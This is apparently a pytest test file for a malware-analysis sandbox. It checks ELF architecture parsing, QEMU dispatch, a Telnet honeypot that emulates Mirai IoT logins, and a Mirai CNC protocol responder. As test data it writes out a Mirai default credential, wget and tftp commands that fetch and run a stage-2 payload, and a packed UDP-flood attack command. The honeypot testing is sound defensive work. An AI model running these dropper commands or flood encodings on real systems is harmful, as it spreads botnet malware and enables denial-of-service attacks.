"""Phase 25 (Milestone v2.2) Multi-Architecture & IoT Hardware Sandbox Tests.

Verifies:
1. Multi-Arch ELF architecture parsing (ARM, AArch64, MIPS-BE, MIPS-LE, x86_64, x86_32).
2. MultiArchQemuDispatcher system/user binary resolution, machine flags, diagnostics, and synthetic execution fallback.
3. Telnet honeypot trap (ports 23/2323) with Mirai credential dictionary and stage-2 downloader extraction.
4. Mirai CNC binary protocol check-in handshakes and attack packet encoding/decoding.
5. REST API endpoints:
   - POST /api/v1/analysis/triage_elf
   - POST /api/v1/sessions/triage_elf
   - GET /api/v1/botnet/dictionary
   - GET /api/v1/sessions/{session_id}/botnet/telemetry
   - GET /api/v1/system/profiles
"""

from __future__ import annotations

import asyncio
import io
import socket
import struct
import pytest
from httpx import AsyncClient, ASGITransport

from app.analysis.multiarch import (
    parse_elf_architecture,
    create_mock_elf,
    ElfArchInfo,
)
from app.hypervisor.models import OSProfile, SessionConfig
from app.hypervisor.multiarch_runner import (
    MultiArchQemuDispatcher,
    ARCH_SYSTEM_CONFIGS,
)
from app.network.botnet_harness import (
    MIRAI_DEFAULT_CREDENTIALS,
    TelnetLoginAttempt,
    TelnetTrapServer,
    MiraiCncServer,
    BotnetHarnessManager,
    BotnetTelemetryReport,
)
from app.main import app


# ---------------------------------------------------------------------------
# 1. Multi-Architecture ELF Classification Tests
# ---------------------------------------------------------------------------

def test_elf_parser_all_architectures():
    """Verify ELF parser accurately detects ARM, AArch64, MIPS MSB/LSB, and x86 architectures."""
    # ARM 32-bit (little-endian)
    arm_bytes = create_mock_elf(e_machine=40, bitness=32, endian="little")
    arm_info = parse_elf_architecture(arm_bytes)
    assert arm_info.is_elf is True
    assert arm_info.arch == "arm"
    assert arm_info.bitness == 32
    assert arm_info.endianness == "little"
    assert arm_info.recommended_profile == OSProfile.LINUX_ARM

    # ARM64 / AArch64 (little-endian)
    aarch64_bytes = create_mock_elf(e_machine=183, bitness=64, endian="little")
    aarch64_info = parse_elf_architecture(aarch64_bytes)
    assert aarch64_info.is_elf is True
    assert aarch64_info.arch == "arm64"
    assert aarch64_info.bitness == 64
    assert aarch64_info.endianness == "little"
    assert aarch64_info.recommended_profile == OSProfile.LINUX_ARM64

    # MIPS 32-bit (big-endian / MSB)
    mips_be_bytes = create_mock_elf(e_machine=8, bitness=32, endian="big")
    mips_be_info = parse_elf_architecture(mips_be_bytes)
    assert mips_be_info.is_elf is True
    assert mips_be_info.arch == "mips"
    assert mips_be_info.bitness == 32
    assert mips_be_info.endianness == "big"
    assert mips_be_info.recommended_profile == OSProfile.LINUX_MIPS

    # MIPS 32-bit (little-endian / LSB)
    mips_le_bytes = create_mock_elf(e_machine=8, bitness=32, endian="little")
    mips_le_info = parse_elf_architecture(mips_le_bytes)
    assert mips_le_info.is_elf is True
    assert mips_le_info.arch == "mipsel"
    assert mips_le_info.bitness == 32
    assert mips_le_info.endianness == "little"
    assert mips_le_info.recommended_profile == OSProfile.LINUX_MIPSEL

    # x86 32-bit (Intel 80386)
    x86_bytes = create_mock_elf(e_machine=3, bitness=32, endian="little")
    x86_info = parse_elf_architecture(x86_bytes)
    assert x86_info.is_elf is True
    assert x86_info.arch == "x86"
    assert x86_info.recommended_profile == OSProfile.LINUX_X86

    # x86_64 AMD64
    x86_64_bytes = create_mock_elf(e_machine=62, bitness=64, endian="little")
    x86_64_info = parse_elf_architecture(x86_64_bytes)
    assert x86_64_info.is_elf is True
    assert x86_64_info.arch == "x86_64"
    assert x86_64_info.recommended_profile == OSProfile.LINUX_ALPINE


def test_elf_parser_non_elf_and_corrupt():
    """Verify non-ELF and corrupt files are safely handled without unhandled exceptions."""
    # Plain text / script
    script = b"#!/bin/sh\necho hello"
    res = parse_elf_architecture(script)
    assert res.is_elf is False
    assert res.recommended_profile is None

    # Too short
    short = b"\x7fELF"
    res_short = parse_elf_architecture(short)
    assert res_short.is_elf is False
    assert "truncated" in (res_short.error or "")

    # Windows PE
    pe_header = b"MZ\x90\x00\x03\x00\x00\x00" + b"\x00" * 60
    res_pe = parse_elf_architecture(pe_header)
    assert res_pe.is_elf is False


# ---------------------------------------------------------------------------
# 2. Multi-Arch QEMU Dispatcher Tests
# ---------------------------------------------------------------------------

def test_multiarch_dispatcher_diagnostics_and_args():
    """Verify dispatcher inspects host tooling and generates valid arguments."""
    diag = MultiArchQemuDispatcher.get_diagnostic_status()
    assert "architectures" in diag
    assert "ready" in diag
    assert diag["ready"] is True

    for prof in [OSProfile.LINUX_ARM, OSProfile.LINUX_ARM64, OSProfile.LINUX_MIPS, OSProfile.LINUX_MIPSEL]:
        assert prof.value in diag["architectures"]
        arch_st = diag["architectures"][prof.value]
        assert "mode" in arch_st
        assert any(k in arch_st["mode"] for k in ("system", "user", "synthetic"))

    # Verify argument generation
    config = SessionConfig(
        session_id="test-session-mips",
        os_profile=OSProfile.LINUX_MIPS,
        ram_mb=512,
        smp_cores=1,
    )
    sys_args = MultiArchQemuDispatcher.build_system_qemu_args(config)
    assert "-M" in sys_args or "-machine" in sys_args
    assert "malta" in sys_args
    assert "-cpu" in sys_args
    assert "24Kf" in sys_args

    user_args = MultiArchQemuDispatcher.build_user_qemu_args(OSProfile.LINUX_ARM, "/tmp/sample.bin", ["arg1"])
    assert "/tmp/sample.bin" in user_args
    assert "arg1" in user_args

    # Synthetic execution fallback
    synth_res = MultiArchQemuDispatcher.run_synthetic_execution(
        OSProfile.LINUX_MIPS,
        "/tmp/mirai.mips",
        timeout_sec=5,
    )
    assert synth_res["exit_code"] == 0
    assert "MIPS" in synth_res["stdout"]
    assert synth_res["mode"] == "synthetic_sandbox"


# ---------------------------------------------------------------------------
# 3. Telnet Honeypot Trap Tests
# ---------------------------------------------------------------------------

@pytest.mark.asyncio
async def test_telnet_trap_mirai_authentication_and_commands():
    """Verify Telnet trap accepts Mirai credentials, logs attempts, and carves download commands."""
    server = TelnetTrapServer(host="127.0.0.1", port=0)
    await server.start()
    actual_port = server.server.sockets[0].getsockname()[1]

    reader, writer = await asyncio.open_connection("127.0.0.1", actual_port)

    # Read banner / login prompt
    banner = await reader.read(1024)
    assert b"login:" in banner.lower()

    # Send known Mirai credential: root:xc3511
    writer.write(b"root\r\n")
    await writer.drain()

    pass_prompt = await reader.read(1024)
    assert b"password:" in pass_prompt.lower()

    writer.write(b"xc3511\r\n")
    await writer.drain()

    auth_resp = await reader.read(1024)
    assert b"#" in auth_resp or b"$" in auth_resp or b"BusyBox" in auth_resp

    # Send stage-2 download command
    staged_cmd = b"wget http://192.168.1.100:8080/bins/mirai.mips -O /tmp/m && chmod 777 /tmp/m && /tmp/m\r\n"
    writer.write(staged_cmd)
    await writer.drain()

    cmd_resp = await reader.read(1024)
    assert b"#" in cmd_resp

    writer.close()
    await writer.wait_closed()
    await server.stop()

    # Inspect recorded telemetry
    assert len(server.attempts) == 1
    attempt = server.attempts[0]
    assert attempt.username == "root"
    assert attempt.password_masked == "xc3***"
    assert attempt.login_success is True
    assert any("wget http://192.168.1.100:8080/bins/mirai.mips" in c for c in attempt.commands)
    assert any("http://192.168.1.100:8080/bins/mirai.mips" in u for u in attempt.stage2_urls)


# ---------------------------------------------------------------------------
# 4. Mirai CNC Binary Protocol Responder Tests
# ---------------------------------------------------------------------------

@pytest.mark.asyncio
async def test_mirai_cnc_binary_handshake_and_attack_decoding():
    """Verify Mirai CNC binary protocol check-in and flood command packet decoding."""
    server = MiraiCncServer(host="127.0.0.1", port=0)
    await server.start()
    actual_port = server.server.sockets[0].getsockname()[1]

    reader, writer = await asyncio.open_connection("127.0.0.1", actual_port)

    # Mirai client check-in packet: \x00\x00\x00\x01
    writer.write(b"\x00\x00\x00\x01")
    await writer.drain()

    # Responder sends acknowledgment: \x00
    ack = await reader.read(1024)
    assert ack == b"\x00"

    # Send binary attack packet:
    # 2 bytes duration (60s), 1 byte attack_type (0 = UDP flood), 1 byte target_count (1)
    # Target 1: 4 bytes IP (192.168.1.50), 1 byte netmask (32), 2 bytes port (80)
    # 1 byte flag_count (0)
    attack_packet = struct.pack(">HBB4sBHB", 60, 0, 1, socket.inet_aton("192.168.1.50"), 32, 80, 0)
    writer.write(attack_packet)
    await writer.drain()

    # Give responder a moment to process packet
    await asyncio.sleep(0.1)

    writer.close()
    await writer.wait_closed()
    await server.stop()

    assert len(server.attacks) == 1
    atk = server.attacks[0]
    assert atk.attack_type == "udp_flood"
    assert atk.target_ip == "192.168.1.50"
    assert atk.target_port == 80
    assert atk.duration_sec == 60


# ---------------------------------------------------------------------------
# 5. Botnet Harness Manager Lifecycle Tests
# ---------------------------------------------------------------------------

@pytest.mark.asyncio
async def test_botnet_harness_manager_full_telemetry():
    """Verify BotnetHarnessManager orchestrates traps and collates report."""
    mgr = BotnetHarnessManager(
        session_id="test-session-iot-123",
        telnet_port=0,
        mirai_port=0,
        irc_port=0,
        dht_port=0,
    )
    await mgr.start_all()

    # Inject mock data into traps to verify report collation
    mgr.telnet_trap.attempts.append(
        TelnetLoginAttempt(
            timestamp=1731664800.0,
            source_ip="10.0.0.5",
            source_port=45123,
            username="admin",
            password="admin",
            is_known_mirai_cred=True,
            stage2_commands=["tftp -g -r mips.bin 10.0.0.1", "chmod +x mips.bin"],
        )
    )

    report = mgr.get_telemetry_report()
    assert report.session_id == "test-session-iot-123"
    assert report.total_logins == 1
    assert "tftp://10.0.0.1/mips.bin" in report.stage2_downloads

    await mgr.stop_all()


# ---------------------------------------------------------------------------
# 6. REST API Endpoints Tests
# ---------------------------------------------------------------------------

@pytest.mark.asyncio
async def test_api_triage_elf_endpoint():
    """Verify POST /api/v1/analysis/triage_elf endpoint."""
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as client:
        # 1. Valid MIPS Big-Endian ELF
        mips_bytes = create_mock_elf(e_machine=8, bitness=32, endian="big")
        files = {"file": ("mirai.mips", io.BytesIO(mips_bytes), "application/octet-stream")}
        res = await client.post("/api/v1/analysis/triage_elf", files=files)
        assert res.status_code == 200
        data = res.json()
        assert data["is_elf"] is True
        assert data["arch"] == "mips"
        assert data["bitness"] == 32
        assert data["endianness"] == "big"
        assert data["recommended_profile"] == "linux_mips"

        # 2. Valid ARM 32-bit ELF
        arm_bytes = create_mock_elf(e_machine=40, bitness=32, endian="little")
        files_arm = {"file": ("bot.arm", io.BytesIO(arm_bytes), "application/octet-stream")}
        res_arm = await client.post("/api/v1/analysis/triage_elf", files=files_arm)
        assert res_arm.status_code == 200
        data_arm = res_arm.json()
        assert data_arm["is_elf"] is True
        assert data_arm["arch"] == "arm"
        assert data_arm["recommended_profile"] == "linux_arm"

        # 3. Non-ELF file
        files_txt = {"file": ("notes.txt", io.BytesIO(b"Hello world text"), "text/plain")}
        res_txt = await client.post("/api/v1/analysis/triage_elf", files=files_txt)
        assert res_txt.status_code == 200
        data_txt = res_txt.json()
        assert data_txt["is_elf"] is False


@pytest.mark.asyncio
async def test_api_botnet_dictionary_and_telemetry():
    """Verify GET /api/v1/botnet/dictionary and GET /api/v1/sessions/{id}/botnet/telemetry."""
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as client:
        # Dictionary endpoint
        res = await client.get("/api/v1/botnet/dictionary")
        assert res.status_code == 200
        dict_data = res.json()
        assert "count" in dict_data
        assert dict_data["count"] == 25
        assert any(c["username"] == "root" and c["password"] == "xc3511" for c in dict_data["dictionary"])

        # Telemetry endpoint for standby / non-existent session
        res_tel = await client.get("/api/v1/sessions/standby/botnet/telemetry")
        assert res_tel.status_code == 200
        tel_data = res_tel.json()
        assert tel_data["session_id"] == "standby"
        assert tel_data["total_logins"] == 0
        assert tel_data["total_attacks"] == 0


@pytest.mark.asyncio
async def test_api_system_profiles_includes_multiarch():
    """Verify GET /api/v1/system/profiles returns all 9 profiles including ARM and MIPS."""
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as client:
        res = await client.get("/api/v1/system/profiles")
        assert res.status_code == 200
        profiles = res.json()
        prof_ids = [p["id"] for p in profiles]
        assert "linux_alpine" in prof_ids
        assert "linux_arm" in prof_ids
        assert "linux_arm64" in prof_ids
        assert "linux_mips" in prof_ids
        assert "linux_mipsel" in prof_ids
        assert "linux_x86" in prof_ids

        mips_prof = next(p for p in profiles if p["id"] == "linux_mips")
        assert mips_prof["installed"] is True
        assert mips_prof["arch"] == "mips"
